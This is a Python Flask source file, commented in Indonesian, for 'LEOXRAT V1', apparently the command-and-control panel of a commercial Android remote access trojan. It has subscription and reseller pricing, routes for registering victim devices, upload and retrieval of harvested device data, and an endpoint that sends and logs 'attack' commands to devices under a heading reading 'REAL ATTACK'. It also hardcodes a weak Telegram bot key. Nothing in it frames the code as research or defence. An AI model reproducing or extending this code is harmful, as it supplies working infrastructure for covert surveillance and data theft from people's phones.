from flask import Flask, render_template, request, redirect, url_for, session, jsonify
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address
from flask_cors import CORS
from datetime import datetime, timedelta
import secrets
import json
import os

from config import Config
from models import db, User, Device, Log, AttackLog
from auth import login_required, owner_required, pt_or_owner_required, rs_or_above_required, log_action, verify_api_key
from utils import (
    send_discord_notification, send_telegram_notification,
    generate_secure_password, sanitize_input, validate_email,
    validate_username, get_client_ip, format_datetime, generate_api_key
)
from database import init_db

app = Flask(__name__)
app.config.from_object(Config)

# ========== DATABASE CONFIG UNTUK RENDER ==========
# Ambil DATABASE_URL dari environment Render
database_url = os.environ.get('DATABASE_URL', 'sqlite:///leox.db')
# Render pake postgres://, harus diubah jadi postgresql://
if database_url.startswith('postgres://'):
    database_url = database_url.replace('postgres://', 'postgresql://', 1)

app.config['SQLALCHEMY_DATABASE_URI'] = database_url
app.config['SQLALCHEMY_TRACK_MODIFICATIONS'] = False
app.config['SECRET_KEY'] = os.environ.get('SECRET_KEY', 'leox-rat-v1-super-secret-2026')

# Security
CORS(app, supports_credentials=True)
limiter = Limiter(
    app=app,
    key_func=get_remote_address,
    default_limits=["200 per day", "50 per hour"]
)

db.init_app(app)
init_db(app)

# ========== HELPER ==========
def get_now():
    return datetime.utcnow()

def check_and_reset_limits(user):
    if user.reset_daily_limit():
        db.session.commit()

# ========== ROUTES ==========
@app.route('/', methods=['GET', 'POST'])
@limiter.limit("10 per minute")
def login():
    if request.method == 'POST':
        email = sanitize_input(request.form.get('email', ''))
        password = request.form.get('password', '')
        
        user = User.query.filter_by(email=email, is_active=True).first()
        
        if user and user.check_password(password):
            if user.expired_at < datetime.utcnow():
                return render_template('login.html', error='❌ Akun expired! Hubungi admin.', now=get_now())
            
            user.last_login = datetime.utcnow()
            user.login_count += 1
            db.session.commit()
            
            session['user_id'] = user.id
            session['email'] = user.email
            session['role'] = user.role
            session['api_key'] = user.api_key
            session.permanent = True
            
            log_action(user.id, 'LOGIN', f'IP: {get_client_ip()}')
            
            return redirect(url_for('dashboard'))
        else:
            return render_template('login.html', error='❌ Email/password salah!', now=get_now())
    
    return render_template('login.html', now=get_now())

@app.route('/register', methods=['GET', 'POST'])
def register():
    if request.method == 'POST':
        email = sanitize_input(request.form.get('email', ''))
        username = sanitize_input(request.form.get('username', ''))
        role = request.form.get('role', 'B')
        duration = request.form.get('duration', 'month1')
        password = request.form.get('password', generate_secure_password())
        
        if not validate_email(email):
            return render_template('register.html', error='Email tidak valid!')
        
        if not validate_username(username):
            return render_template('register.html', error='Username tidak valid!')
        
        if User.query.filter_by(email=email).first():
            return render_template('register.html', error='Email sudah terdaftar!')
        
        if User.query.filter_by(username=username).first():
            return render_template('register.html', error='Username sudah terdaftar!')
        
        # Hitung expired berdasarkan durasi
        days_map = {
            'B': {'month1': 30, 'month2': 60, 'year': 365, 'permanent': 3650},
            'RS': {'month1': 30, 'month2': 60, 'year': 365, 'permanent': 3650},
            'PT': {'permanent': 3650}
        }
        
        days = days_map.get(role, {}).get(duration, 30)
        expired_at = datetime.utcnow() + timedelta(days=days)
        
        # Buat user baru
        new_user = User(
            email=email,
            username=username,
            role=role,
            api_key=generate_api_key(),
            expired_at=expired_at,
            duration_type=duration
        )
        new_user.set_password(password)
        
        db.session.add(new_user)
        db.session.commit()
        
        log_action(new_user.id, 'REGISTER', f'New user registered: {email} role: {role}')
        
        # Auto login setelah register
        session['user_id'] = new_user.id
        session['email'] = new_user.email
        session['role'] = new_user.role
        session['api_key'] = new_user.api_key
        
        return redirect(url_for('dashboard'))
    
    return render_template('register.html', now=get_now())

@app.route('/prices')
def prices():
    prices_data = {
        'B': [
            {'duration': '1 Bulan', 'price': 35000, 'benefits': ['Akses LEOXRAT V1', 'Free Update']},
            {'duration': '2 Bulan', 'price': 40000, 'benefits': ['Akses LEOXRAT V1', 'Free Update']},
            {'duration': '1 Tahun', 'price': 45000, 'benefits': ['Akses LEOXRAT V1', 'Free Update']},
            {'duration': 'Permanent', 'price': 50000, 'benefits': ['Akses LEOXRAT V1', 'Free Update']}
        ],
        'RS': [
            {'duration': '1 Bulan', 'price': 40000, 'benefits': ['Akses LEOXRAT V1', 'Free Update', 'Add User (3x/hari)', 'Dapat Keuntungan']},
            {'duration': '2 Bulan', 'price': 45000, 'benefits': ['Akses LEOXRAT V1', 'Free Update', 'Add User (3x/hari)', 'Dapat Keuntungan']},
            {'duration': '1 Tahun', 'price': 50000, 'benefits': ['Akses LEOXRAT V1', 'Free Update', 'Add User (3x/hari)', 'Dapat Keuntungan']},
            {'duration': 'Permanent', 'price': 55000, 'benefits': ['Akses LEOXRAT V1', 'Free Update', 'Add User (3x/hari)', 'Dapat Keuntungan']}
        ],
        'PT': [
            {'duration': 'Permanent', 'price': 60000, 'benefits': ['Akses LEOXRAT V1', 'Free Update', 'Add User (10x/hari)', 'Dapat Keuntungan Besar']}
        ]
    }
    return render_template('prices.html', prices=prices_data, now=get_now())

@app.route('/dashboard')
@login_required
def dashboard():
    user = User.query.get(session['user_id'])
    if not user:
        session.clear()
        return redirect(url_for('login'))
    
    check_and_reset_limits(user)
    
    # Tampilkan user berdasarkan role
    if user.is_owner():
        users = User.query.all()
        devices = Device.query.all()
    elif user.is_pt() or user.is_rs():
        users = User.query.filter_by(created_by=user.id).all()
        devices = Device.query.filter_by(user_id=user.id).all()
    else:
        users = []
        devices = Device.query.filter_by(user_id=user.id).all()
    
    return render_template('dashboard.html', 
                         user=user, 
                         users=users, 
                         devices=devices,
                         now=get_now(),
                         format_datetime=format_datetime)

@app.route('/device/<int:device_id>')
@login_required
def device_control(device_id):
    user = User.query.get(session['user_id'])
    if not user:
        session.clear()
        return redirect(url_for('login'))
    
    device = Device.query.get_or_404(device_id)
    
    if not user.is_owner() and device.user_id != user.id:
        return redirect(url_for('dashboard'))
    
    return render_template('device.html', device=device, now=get_now())

# ========== USER MANAGEMENT ==========
@app.route('/admin/user/add', methods=['POST'])
@login_required
@limiter.limit("20 per day")
def add_user():
    current_user = User.query.get(session['user_id'])
    if not current_user:
        return jsonify({'status': 'error', 'message': 'Session expired! Please login again.'}), 401
    
    if not current_user.can_add_user():
        return jsonify({'status': 'error', 'message': 'You do not have permission to add users!'}), 403
    
    check_and_reset_limits(current_user)
    
    if not current_user.can_add_user():
        return jsonify({'status': 'error', 'message': 'Daily limit reached!'}), 400
    
    email = sanitize_input(request.form.get('email', ''))
    username = sanitize_input(request.form.get('username', ''))
    password = request.form.get('password', generate_secure_password())
    duration = request.form.get('duration', 'month1')
    
    if current_user.is_owner():
        role = request.form.get('role', 'B')
    else:
        role = 'B'
    
    if not validate_email(email):
        return jsonify({'status': 'error', 'message': 'Invalid email!'}), 400
    
    if not validate_username(username):
        return jsonify({'status': 'error', 'message': 'Invalid username!'}), 400
    
    if User.query.filter_by(email=email).first():
        return jsonify({'status': 'error', 'message': 'Email already exists!'}), 400
    
    if User.query.filter_by(username=username).first():
        return jsonify({'status': 'error', 'message': 'Username already exists!'}), 400
    
    days_map = {'month1': 30, 'month2': 60, 'year': 365, 'permanent': 3650}
    days = days_map.get(duration, 30)
    expired_at = datetime.utcnow() + timedelta(days=days)
    
    new_user = User(
        email=email,
        username=username,
        role=role,
        api_key=generate_api_key(),
        expired_at=expired_at,
        duration_type=duration,
        created_by=current_user.id
    )
    new_user.set_password(password)
    
    db.session.add(new_user)
    current_user.daily_add_count += 1
    db.session.commit()
    
    log_action(current_user.id, 'ADD_USER', f'Added user: {email} role: {role}')
    
    return jsonify({
        'status': 'success',
        'message': 'User created successfully!',
        'user': {
            'id': new_user.id,
            'email': new_user.email,
            'username': new_user.username,
            'role': new_user.role,
            'api_key': new_user.api_key,
            'expired': new_user.expired_at.isoformat()
        },
        'password': password
    })

@app.route('/admin/user/delete/<int:user_id>', methods=['POST'])
@owner_required
def delete_user(user_id):
    current_user = User.query.get(session['user_id'])
    if not current_user:
        return jsonify({'status': 'error', 'message': 'Session expired!'}), 401
    
    if user_id == 1:
        return jsonify({'status': 'error', 'message': 'Cannot delete owner!'}), 400
    
    user = User.query.get(user_id)
    if not user:
        return jsonify({'status': 'error', 'message': 'User not found!'}), 404
    
    log_action(session['user_id'], 'DELETE_USER', f'Deleted user: {user.email}')
    
    db.session.delete(user)
    db.session.commit()
    
    return jsonify({'status': 'success', 'message': 'User deleted!'})

# ========== TELEGRAM BOT API ENDPOINTS ==========
@app.route('/api/telegram/add_user', methods=['POST'])
def telegram_add_user():
    """API untuk bot Telegram nambah user"""
    data = request.json
    api_key = data.get('api_key')
    
    if api_key != '281235':
        return jsonify({'status': 'error', 'message': 'Unauthorized'}), 401
    
    email = data.get('email')
    username = data.get('username')
    role = data.get('role', 'B')
    duration = data.get('duration', 'month1')
    password = data.get('password', generate_secure_password())
    
    # Validasi
    if not validate_email(email):
        return jsonify({'status': 'error', 'message': 'Invalid email'}), 400
    
    if not validate_username(username):
        return jsonify({'status': 'error', 'message': 'Invalid username'}), 400
    
    if User.query.filter_by(email=email).first():
        return jsonify({'status': 'error', 'message': 'Email exists'}), 400
    
    if User.query.filter_by(username=username).first():
        return jsonify({'status': 'error', 'message': 'Username exists'}), 400
    
    # Hitung expired
    days_map = {'month1': 30, 'month2': 60, 'year': 365, 'permanent': 3650}
    days = days_map.get(duration, 30)
    expired_at = datetime.utcnow() + timedelta(days=days)
    
    # Buat user baru
    owner = User.query.filter_by(role='owner').first()
    new_user = User(
        email=email,
        username=username,
        role=role,
        api_key=generate_api_key(),
        expired_at=expired_at,
        duration_type=duration,
        created_by=owner.id if owner else None
    )
    new_user.set_password(password)
    
    db.session.add(new_user)
    db.session.commit()
    
    log_action(owner.id if owner else 1, 'TELEGRAM_ADD', f'Added user: {email} role: {role}')
    
    return jsonify({
        'status': 'success',
        'message': 'User created',
        'user': {
            'email': email,
            'username': username,
            'role': role
        },
        'password': password
    })

@app.route('/api/telegram/check_user', methods=['GET'])
def telegram_check_user():
    """Cek apakah user sudah ada"""
    api_key = request.args.get('api_key')
    email = request.args.get('email')
    
    if api_key != '281235':
        return jsonify({'status': 'error', 'message': 'Unauthorized'}), 401
    
    user = User.query.filter_by(email=email).first()
    
    return jsonify({
        'exists': user is not None,
        'email': email
    })

@app.route('/api/telegram/stats', methods=['GET'])
def telegram_stats():
    """Statistik untuk bot"""
    api_key = request.args.get('api_key')
    
    if api_key != '281235':
        return jsonify({'status': 'error', 'message': 'Unauthorized'}), 401
    
    total_users = User.query.count()
    total_devices = Device.query.count()
    
    return jsonify({
        'total_users': total_users,
        'total_devices': total_devices
    })

# ========== API DEVICE (REAL ATTACK) ==========
@app.route('/api/device/register', methods=['POST'])
@limiter.limit("10 per minute")
def register_device():
    data = request.json
    api_key = data.get('api_key')
    device_id = data.get('device_id')
    device_name = data.get('device_name', 'Unknown')
    device_model = data.get('device_model', 'Unknown')
    android_version = data.get('android_version', 'Unknown')
    
    user = User.query.filter_by(api_key=api_key, is_active=True).first()
    if not user or user.expired_at < datetime.utcnow():
        return jsonify({'status': 'error', 'message': 'Invalid or expired API key'}), 401
    
    device = Device.query.filter_by(device_id=device_id).first()
    if not device:
        device = Device(
            user_id=user.id,
            device_id=device_id,
            device_name=device_name,
            device_model=device_model,
            android_version=android_version,
            api_key=api_key
        )
        db.session.add(device)
    else:
        device.device_name = device_name
        device.device_model = device_model
        device.android_version = android_version
        device.api_key = api_key
        device.user_id = user.id
    
    device.last_online = datetime.utcnow()
    db.session.commit()
    
    return jsonify({'status': 'success', 'device_id': device.id})

@app.route('/api/device/<int:device_id>/data', methods=['POST'])
@limiter.limit("30 per minute")
def update_device_data(device_id):
    data = request.json
    api_key = data.get('api_key')
    data_type = data.get('type')
    content = data.get('data')
    
    device = Device.query.get(device_id)
    if not device:
        return jsonify({'status': 'error', 'message': 'Device not found'}), 404
    
    user = User.query.filter_by(api_key=api_key).first()
    if not user or user.id != device.user_id:
        return jsonify({'status': 'error', 'message': 'Unauthorized'}), 401
    
    device.update_data(data_type, content)
    db.session.commit()
    
    return jsonify({'status': 'success'})

@app.route('/api/device/<int:device_id>/data/<data_type>', methods=['GET'])
@limiter.limit("30 per minute")
def get_device_data(device_id, data_type):
    api_key = request.args.get('api_key')
    
    device = Device.query.get(device_id)
    if not device:
        return jsonify({'status': 'error', 'message': 'Device not found'}), 404
    
    user = User.query.filter_by(api_key=api_key).first()
    if not user or user.id != device.user_id:
        return jsonify({'status': 'error', 'message': 'Unauthorized'}), 401
    
    device.last_online = datetime.utcnow()
    db.session.commit()
    
    data = device.get_data(data_type)
    
    return jsonify({
        'status': 'success',
        'type': data_type,
        'data': data,
        'count': len(data) if isinstance(data, list) else 1
    })

@app.route('/api/device/<int:device_id>/command', methods=['POST'])
@limiter.limit("30 per minute")
def device_command(device_id):
    data = request.json
    api_key = data.get('api_key')
    command = data.get('command')
    params = data.get('params', {})
    
    device = Device.query.get(device_id)
    if not device:
        return jsonify({'status': 'error', 'message': 'Device not found'}), 404
    
    user = User.query.filter_by(api_key=api_key).first()
    if not user or user.id != device.user_id:
        return jsonify({'status': 'error', 'message': 'Unauthorized'}), 401
    
    device.last_online = datetime.utcnow()
    
    # Log attack
    attack = AttackLog(
        device_id=device.id,
        user_id=user.id,
        attack_type=command,
        status='sent',
        result=json.dumps(params)
    )
    db.session.add(attack)
    db.session.commit()
    
    log_action(user.id, 'DEVICE_COMMAND', f'Command {command} sent to {device_id}')
    
    return jsonify({
        'status': 'success',
        'command': command,
        'params': params,
        'timestamp': datetime.utcnow().isoformat()
    })

# ========== LOGOUT ==========
@app.route('/logout')
def logout():
    if 'user_id' in session:
        log_action(session['user_id'], 'LOGOUT', f'IP: {get_client_ip()}')
    session.clear()
    return redirect(url_for('login'))

# ========== ERROR HANDLERS ==========
@app.errorhandler(404)
def not_found(e):
    return render_template('login.html', error='404 - Page not found'), 404

@app.errorhandler(429)
def ratelimit_handler(e):
    return jsonify({'status': 'error', 'message': 'Rate limit exceeded'}), 429

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)